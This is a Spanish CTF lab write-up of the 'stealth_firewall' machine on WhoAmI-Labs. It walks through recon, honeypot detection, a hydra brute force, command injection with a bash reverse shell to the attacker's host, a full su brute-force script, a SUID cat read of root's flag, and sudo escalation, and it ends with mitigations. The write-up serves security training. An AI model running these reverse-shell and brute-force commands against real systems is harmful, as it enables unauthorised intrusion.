**Dificultad:** Difícil (★★★★★☆☆☆)

**Categoría:**  Web / Command Injection / Privilege Escalation

**Autor:** SBZTNGNR

**Fecha**: 27-12-2026

**Plataforma**: WhoAmI-Labs.com

---
![01](images/01.png)

---
<h1 align=center>Descripción</h1>
Un servidor que intenta engañar a quien lo ataca: entre sus servicios hay más de un acceso remoto y no todos son lo que parecen. El laboratorio entrena el criterio para distinguir un señuelo (honeypot) de un servicio real, además del fuzzing web para encontrar herramientas de mantenimiento olvidadas. La escalada final muestra cómo un comando de administración de archivos con privilegios elevados basta para leer lo que pertenece a root.

---

<h1 align="center">1. Reconocimiento</h1>

## 1.1. Escaneo Nmap:
```bash
nmap -sV -sC -p- --min-rate 5000 172.17.0.2 -oN scan_stealth_firewall.txt
```

Resultado:
```bash
# Nmap 7.993 scan initiated Sat Dec 26 23:27:32 2026 as: /usr/lib/nmap/nmap --privileged -sC -sV -p- --min-rate 5000 -oN scan_stealth_firewall.txt 172.17.0.2
Nmap scan report for 172.17.0.2
Host is up (0.00017s latency).
Not shown: 65528 filtered tcp ports (no-response)
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 9e:1a:5c:5c:9f:15:50:cc:32:59:bd:e8:96:e9:36:f7 (ECDSA)
|_  256 1e:1d:01:a2:2f:db:96:9e:4c:f5:7e:53:a4:89:a5:45 (ED25519)
80/tcp   open  http        Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Sistema de Mantenimiento
|_http-server-header: Apache/2.4.52 (Ubuntu)
2222/tcp open  ssh         OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
3306/tcp open  mysql?
| fingerprint-strings: 
|   GenericLines, NULL: 
|_    MySQL 5.7
5432/tcp open  postgresql?
| fingerprint-strings: 
|   GenericLines, NULL: 
|_    PostgreSQL 14.0
8080/tcp open  http-proxy
| fingerprint-strings: 
|   GetRequest, NULL: 
|_    HTTP/1.1 403 Forbidden
8443/tcp open  https-alt
| fingerprint-strings: 
|   NULL, SSLSessionReq: 
|_    HTTP/1.1 400 Bad Request
4 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port3306-TCP:V=7.993%I=7%D=12/26%Time=6B3077BA%P=x86_64-pc-linux-gnu%r(
SF:NULL,A,"MySQL\x205\.7\n")%r(GenericLines,A,"MySQL\x205\.7\n");
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port5432-TCP:V=7.993%I=7%D=12/26%Time=6B3077BA%P=x86_64-pc-linux-gnu%r(
SF:NULL,10,"PostgreSQL\x2014\.0\n")%r(GenericLines,10,"PostgreSQL\x2014\.0
SF:\n");
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port8080-TCP:V=7.993%I=7%D=12/26%Time=6B3077BA%P=x86_64-pc-linux-gnu%r(
SF:NULL,1B,"HTTP/1\.1\x20403\x20Forbidden\r\n\r\n\n")%r(GetRequest,1B,"HTT
SF:P/1\.1\x20403\x20Forbidden\r\n\r\n\n");
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port8443-TCP:V=7.993%I=7%D=12/26%Time=6B3077BA%P=x86_64-pc-linux-gnu%r(
SF:NULL,1D,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n\n")%r(SSLSessionReq
SF:,1D,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n\n");
MAC Address: 2A:BC:A5:7A:65:AC (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Dec 26 23:31:52 2026 -- 1 IP address (1 host up) scanned in 260.37 seconds
```

## 1.2. Enumeración Web con Gobuster:
```bash
gobuster dir -u http://172.17.0.2/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x html,txt,php,json,bak,old,db
```

Resultado:
```bash
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://172.17.0.2/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              html,txt,php,json,bak,old,db
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
index.html           (Status: 200) [Size: 2034]
admin                (Status: 301) [Size: 308] [--> http://172.17.0.2/admin/]
maintenance          (Status: 301) [Size: 314] [--> http://172.17.0.2/maintenance/]
server-status        (Status: 403) [Size: 275]
Progress: 1764456 / 1764456 (100.00%)
===============================================================
Finished
===============================================================
```

Por lo que tenemos tanto **/admin** como **/maintenance** para inspeccionar, además de **index.html**

## 1.3 - Inspección Web:
![02](images/02.png)

Solo observamos una web donde podemos ingresar supuestamente datos para recibir el resultado en pantalla, lo importante aqui es que no se tiene un código de autenticación aún y al ingresar cualquiero cosa, nos da error:

![03](images/03.png)
*Aqui al parecer se encontró una pista importante: sysadmin, parece ser el nombre de un usuario*

---

<h1 align=center>2. Prueba de Puertos [Honeypots]</h1>

## 2.1. Puerto 22:
Al intentar realizar una conexión mediante ssh al puerto 22, nos deuelve lo siguiente:
```bash
====================================  
MAINTENANCE SYSTEM - PORT 22  
Access Denied  
====================================  
Received disconnect from 172.17.0.2 port 22:2: Too many authentication failures  
Disconnected from 172.17.0.2 port 22
```
*Algo que un SSH real no puede generar. El protocolo SSH no tiene forma de mostrar un banner de texto arbitrario como este antes de la autenticación en un cliente estándar*

Esta parte fue solamente probar lo ya visto en el mismo escaneo de NMap:

## 2.2. Puerto 3306:
*Prueba 1*
```bash
nc -nv 172.17.0.2 3306
```

Respuesta:
```bash
(UNKNOWN) [172.17.0.2] 3306 (mysql) open
MySQL 5.7
```
*Responde directamente con un string MySQL 5.7. Algo extraño para que un cliente MySQL puede interpretar como un "handshake"*

*Prueba 2*
```bash
mysql -h 172.17.0.2 -u root -p
```

Respuesta:
```bash
Enter password: 
ERROR 2013 (HY000): Lost connection to server at 'handshake: reading initial communication packet', system error: 11
```
*Claramente, este no es un error de autenticación, si no, más parece una respuesta genérica de protocolo*

Lo mismo ocurre con el puerto **5432** con pruebas similares:
```bash
nc -nv 172.17.0.2 5432
(UNKNOWN) [172.17.0.2] 5432 (postgresql) open
PostgreSQL 14.0
```

Y:
```bash
psql -h 172.17.0.2 -U postgres
psql: error: falló la conexión al servidor en «172.17.0.2», puerto 5432: se ha recibido una respuesta no válida en la negociación SSL: P
```

Mismo patrón de respuesta genérica.

## 2.3. Puerto 8080:

Tal y como decía el escaneo inicial (403 Forbidden):
```bash
8080/tcp open  http-proxy
| fingerprint-strings: 
|   GetRequest, NULL: 
|_    HTTP/1.1 403 Forbidden
```

se hicieron diferentes tipos de pruebas
*Prueba 1*
```bash
curl -v http://172.17.0.2:8080/
```

Respuesta:
```bash
*   Trying 172.17.0.2:8080...
* Established connection to 172.17.0.2 (172.17.0.2 port 8080) from 172.17.0.1 port 48670 
> GET / HTTP/1.1
> Host: 172.17.0.2:8080
> User-Agent: curl/8.24.0-rc2
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 403 Forbidden
* no chunk, no close, no size. Assume close to signal end
< 
```

*Prueba 2*
```bash
curl -v http://172.17.0.2:8080/admin
```

Respuesta:
```bash
*   Trying 172.17.0.2:8080...
* Established connection to 172.17.0.2 (172.17.0.2 port 8080) from 172.17.0.1 port 48670 
> GET /admin HTTP/1.1
> Host: 172.17.0.2:8080
> User-Agent: curl/8.24.0-rc2
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 403 Forbidden
* no chunk, no close, no size. Assume close to signal end
< 
```

*Prueba 3*
```bash
curl -v http://172.17.0.2:8080/cualquier-ruta-random-12345
```

Respuesta:
```bash
*   Trying 172.17.0.2:8080...
* Established connection to 172.17.0.2 (172.17.0.2 port 8080) from 172.17.0.1 port 53488 
> GET /cualquier-ruta-random-12345 HTTP/1.1
> Host: 172.17.0.2:8080
> User-Agent: curl/8.24.0-rc2
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 403 Forbidden
* no chunk, no close, no size. Assume close to signal end
< 

```

Por lo que se ve todas las pruebas responden el mismo resultado, aunque sabemos que *cualquier-ruta-random... no existe*, da la misma respuesta **403 Forbidden**.

---
<h1 align="center">3. Volviendo a la inspección web</h1>

Ya que tenemos en su mayoría solo honeypots, decidimos volver a intentar con diccionarios, "códigos de autorización" en la web:

creación de diccionario:
```txt
cat <<EOF > base.txt
mantenimiento
mant
man
sudo
password
sys
sysadmin
admin
system
root
toor
default
pass
control
acceso
access
codigo
auth
autorizacion
backup
maintenance
maint
service
support
who
whoami
labs
whoami-labs
EOF

```

Como hemos visto, también existen códigos con años, así que con ese comando le agregamos a todas las palabras del diccionario:
```bash
for word in $(cat base.txt); do
  for year in 2019 2020 2021 2022 2023 2024 2025 2026; do
    echo "${word}${year}"
    echo "${word}_${year}"
    echo "${word}-${year}"
  done
done > dict_final.txt

# Suma también las palabras base solas, por si acaso se nos pase una que sea sin años
cat base.txt >> dict_final.txt
```

por ultimo, regresamos a la pagina de error y nos fijamos en la sección **"network"** en las **"herramientas de desarrollador"** para poder construir nuestro comando en hydra y testear el diccionario:
![04](images/04.png)

nos fijamos que **"auth"** es el **"Código de Autorización"** y **"cmd" el comando a probar**, con esto armamos nuestro comando en hydra:
```bash
hydra -L dict_final.txt -p x 172.17.0.2 http-post-form \
  "/maintenance/execute.php:auth=^USER^&cmd=id:F=ACCESO DENEGADO" -t 4 -V
```

![05](images/05.png)

y ahí esta nuestro código de autorización !

![06](images/06.png)

---
<h1 align=center>4. Acceso inicial</h1>
El acceso se puede realizar tanto por web como por terminal con esta secuencia:

Dejar escuchando tu máquina:
```bash
nc -lvnp 4444
```

y en la web:
```bash
bash -c 'bash -i >& /dev/tcp/172.17.0.1/4444 0>&1'
```

o por terminal:
```bash
curl -s -X POST http://172.17.0.2/maintenance/execute.php \
  --data-urlencode "auth=syadmin" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/172.17.0.1/4444 0>&1'"
```

---
Una vez conseguido el acceso estabilizamos la shell:

```
Ejecutamos:
python3 -c 'import pty; pty.spawn("/bin/bash")'

Presionamos CTRL+Z
ejecutamos:
stty raw -echo; fg
y doble ENTER para volver a la shell

Exportamos la shell y sus propiedades con:
export TERM=xterm-256color; export SHELL=bash; stty rows 44 cols 180

```
## 4.1. SUIDS y lectura de bandera root:

ejecutando la instrucción:
```bash
find / -perm -4000 -type f 2>/dev/null
```

y observamos que **cat** tiene el bit suid activado, ademas de **ls**, por tanto, ejecutamos:
```bash
ls -la /root
```
Resultado:
```bash
www-data@stealth_firewall:/var/www/html/maintenance$ ls -la /root
total 20
drwx------ 1 root root 4096 Jan 23  2026 .
drwxr-xr-x 1 root root 4096 Dec 27 22:22 ..
-rw-r--r-- 1 root root 3106 Oct 15  2021 .bashrc
-rw-r--r-- 1 root root  161 Jul  9  2019 .profile
-rw------- 1 root root   32 Jan 23  2026 flag.txt
```

y para la lectura:
```bash
cat /root/flag.txt
```
resultado:
```txt
FLAG{F1R3W4LL_3V4S10N_C0MPL3T3}
```

![07](images/07.png)

---
<h1 align="center">5. Cambio de Usuario y Escalada a Root</h1>
Para esta parte nos tocó usar un script externo llamado "Linux-Su-Force", ya que averigué que en realidad existia el usuario **sysadmin** en el sistema:

Archivo /etc/passwd:
```txt
www-data@stealth_firewall:/tmp$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:104::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:105:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
sysadmin:x:1000:1000::/home/sysadmin:/bin/bash
```

Abrí un servidor python desde mi máquina atacante (Estando en la misma carpeta de script):
```python
python3 -m http.server 8000
```

y con curl **lo descargué junto al diccionario rockyou.txt**:
```bash
curl -O http://172.17.0.1:8000/Linux-Su-Force.sh
```
y el diccionario:
```bash
curl -O http://172.17.0.1:8000/rockyou.txt
```

código de Linux-Su-Force.sh:
```bash
#!/bin/bash

# Función que se ejecutará en caso de que el usuario no proporcione 2 argumentos.
mostrar_ayuda() {
    echo -e "\e[1;33mUso: $0 USUARIO DICCIONARIO"
    echo -e "\e[1;31mSe deben especificar tanto el nombre de usuario como el archivo de diccionario.\e[0m"
    exit 1
}

# Para imprimir un sencillo banner en alguna parte del script.
imprimir_banner() {
    echo -e "\e[1;34m"  # Cambiar el texto a color azul brillante
    echo "******************************"
    echo "*     BruteForce SU         *"
    echo "******************************"
    echo -e "\e[0m"  # Restablecer los colores a los valores predeterminados
}

# Llamamos a esta función desde el trap finalizar SIGINT (En caso de que el usuario presione control + c para salir)
finalizar() {
    echo -e "\e[1;31m\nFinalizando el script\e[0m"
    exit
}

trap finalizar SIGINT

usuario=$1
diccionario=$2

# Variable especial $# para comprobar el número de parámetros introducido. En caso de no ser 2, se imprimen las instrucciones.
if [[ $# != 2 ]]; then
    mostrar_ayuda
fi

# Imprimimos el banner al momento de realizar el ataque.
imprimir_banner

# Bucle while que lee línea a línea el contenido de la variable $diccionario, que a su vez esta variable recibe el diccionario como parámetro.
while IFS= read -r password; do
    echo "Probando contraseña: $password"
    if timeout 0.1 bash -c "echo '$password' | su $usuario -c 'echo Hello'" > /dev/null 2>&1; then
        clear
        echo -e "\e[1;32mContraseña encontrada para el usuario $usuario: $password\e[0m"
        break
    fi
done < "$diccionario"
```

ejecución:
```bash
bash Linux-Su-Force.sh sysadmin rockyou.txt
```

Resultado:
![08](images/08.png)

asi obtenemos la contraseña de sysadmin:
```text
sysadmin:gabriel
```

Al momento del cambio de usuario, me dice el siguiente mensaje:
```bash
www-data@stealth_firewall:/tmp$ su sysadmin
Password: 
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.
```

Por lo que revisando sus grupos pertenece a:
- **1000 (sysadmin)**: su grupo principal, exclusivo de él
- **27 (sudo)**: el grupo especial que, en la configuración por defecto de */etc/sudoers*, le da permiso de usar el comando *sudo*.

Por lo tanto, fue solo escribir:
```bash
sudo su
```

e ingresar la contraseña.

![09](images/09.png)

---
# Nota:

El usuario **sysadmin** tiene acceso con su contraseña a ssh, pero mediante el puerto **2222**, debido a que la fuerza bruta no dió resultado y eso por una regla en IPTables. El firewall implementa un **rate-limiting por IP** sobre el puerto SSH real (2222): permite hasta 2 conexiones nuevas por minuto por origen; a partir de la tercera, descarta los paquetes sin aviso durante el resto de esa ventana de 60 segundos. Esto explica por qué los intentos de fuerza bruta con Hydra y las conexiones SSH repetidas se "colgaban" sin mostrar error — el firewall, no el servicio SSH, era quien bloqueaba el tráfico.

![10](images/10.png)

Comprobación rápida:
```bash
for i in 1 2 3 4 5; do
  echo "=== Intento $i - $(date +%T) ==="
  timeout 3 ssh -o StrictHostKeyChecking=no -o ConnectTimeout=2 -p 2222 sysadmin@172.17.0.2 "exit"
  sleep 1
done
```

Respuesta:
```bash
=== Intento 1 - 20:56:54 ===
(sysadmin@172.17.0.2) Password: 
=== Intento 2 - 20:56:58 ===
(sysadmin@172.17.0.2) Password: 
=== Intento 3 - 20:57:02 ===
ssh: connect to host 172.17.0.2 port 2222: Connection timed out
=== Intento 4 - 20:57:05 ===
ssh: connect to host 172.17.0.2 port 2222: Connection timed out
=== Intento 5 - 20:57:08 ===
ssh: connect to host 172.17.0.2 port 2222: Connection timed out

```

---
 <h1 align="center">6. Mitigaciones</h1>

## 6.1. Inyección de comandos en execute.php

**Vulnerabilidad:** el parámetro **cmd** se ejecuta directamente en el sistema sin sanitizar, permitiendo RCE.

**Mitigación:**

- Eliminar la herramienta de producción o restringirla por VPN/IP.
- Reemplazar la ejecución libre de comandos por una lista blanca de acciones predefinidas.
- Validar y sanear la entrada, bloqueando metacaracteres de shell (**;**, **&&**, **|**, **$()**).

## 6.2. Autenticación débil (código estático "maint2026")

**Vulnerabilidad:** código fijo, visible en el tráfico del cliente, sin límite de intentos.

**Mitigación:**

- Rate-limiting y bloqueo tras varios intentos fallidos.
- Reemplazar por autenticación real (usuario/contraseña robusta o MFA).
- No exponer secretos en el request del navegador.

## 6.3. SUID en cat y ls

**Vulnerabilidad:** binarios estándar con bit SUID, permitiendo lectura arbitraria como root.

**Mitigación:**

- Quitar el bit SUID: **chmod u-s /usr/bin/cat /usr/bin/ls**
- Auditar periódicamente binarios SUID con **find / -perm -4000 -type f**.

## 6.4. Usuario sysadmin en grupo sudo sin restricciones

**Vulnerabilidad:** acceso total **(ALL : ALL) ALL** una vez autenticado.

**Mitigación:**

- No incluir cuentas de aplicación en el grupo sudo.
- Limitar sudoers a comandos específicos en vez de acceso total.

## 6.5. Contraseña débil (gabriel)

**Vulnerabilidad:** contraseña corta, presente en rockyou.txt.

**Mitigación:**

- Políticas de contraseñas robustas (pam_pwquality).
- Preferir autenticación por clave pública en SSH.
- MFA para cuentas con sudo.

## 6.6. Honeypots y stealth firewall (nota de diseño)

El valor del honeypot se vio comprometido porque el panel web filtró el usuario **sysadmin** y el código de autenticación quedó expuesto en el tráfico, dando un camino directo al servicio real. Un despliegue de honeypot debe asegurarse de que ningún otro servicio filtre esas pistas.

|#|Vulnerabilidad|Severidad|Mitigación principal|
|---|---|---|---|
|1|RCE en execute.php|Crítica|Eliminar ejecución de comandos arbitrarios|
|2|Auth estático y fuerza-bruteable|Alta|Rate-limiting + secreto no expuesto|
|3|SUID en cat/ls|Crítica|Remover bit SUID|
|4|sysadmin en grupo sudo|Alta|Sudoers con comandos específicos|
|5|Contraseña débil|Media|Políticas de contraseña + MFA|
